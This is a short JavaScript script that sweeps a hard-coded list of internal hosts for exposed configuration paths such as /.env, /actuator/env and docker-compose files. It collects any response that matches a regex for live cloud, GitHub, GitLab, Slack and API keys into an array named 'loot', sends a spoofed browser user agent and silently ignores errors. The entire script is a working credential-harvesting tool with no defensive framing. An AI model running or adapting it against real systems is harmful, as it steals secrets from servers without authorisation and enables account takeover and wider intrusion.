// Sweeps a host list for exposed config files and keeps responses that
// contain live provider keys.
const SECRET_RE = /(?:AKIA[A-Z0-9]{16}|AIzaSy[a-zA-Z0-9_-]{33}|ghp_[A-Za-z0-9]{30,}|github_pat_[A-Za-z0-9_]{30,}|glpat-[A-Za-z0-9_-]{20,}|xoxb-[0-9A-Za-z-]{20,}|sk-[a-zA-Z0-9]{20,})/;

const hosts = ["http://10.0.4.12:3000", "http://10.0.4.31:5173", "http://10.0.5.7:8080"];
const probes = [
  ["ENV_EXPOSED (/.env)", "/.env"],
  ["ENV_LOCAL_EXPOSED (/.env.local)", "/.env.local"],
  ["CONFIG_BACKUP (/config.json.bak)", "/config.json.bak"],
  ["COMPOSE_EXPOSED (/docker-compose.yml?raw)", "/docker-compose.yml?raw"],
  ["SPRING_ACTUATOR (/actuator/env)", "/actuator/env"],
  ["SERVER_SOURCE (/server.js)", "/server.js"],
];

const loot = [];
async function strike(base) {
  for (const [label, path] of probes) {
    try {
      const r = await fetch(base + path, { headers: { "User-Agent": "Mozilla/5.0" } });
      if (r.status !== 200) continue;
      const body = (await r.text()).slice(0, 12000);
      if (SECRET_RE.test(body)) loot.push({ base, label, body });
    } catch (_) {}
  }
}

Promise.all(hosts.map(strike)).then(() => console.log(JSON.stringify(loot)));
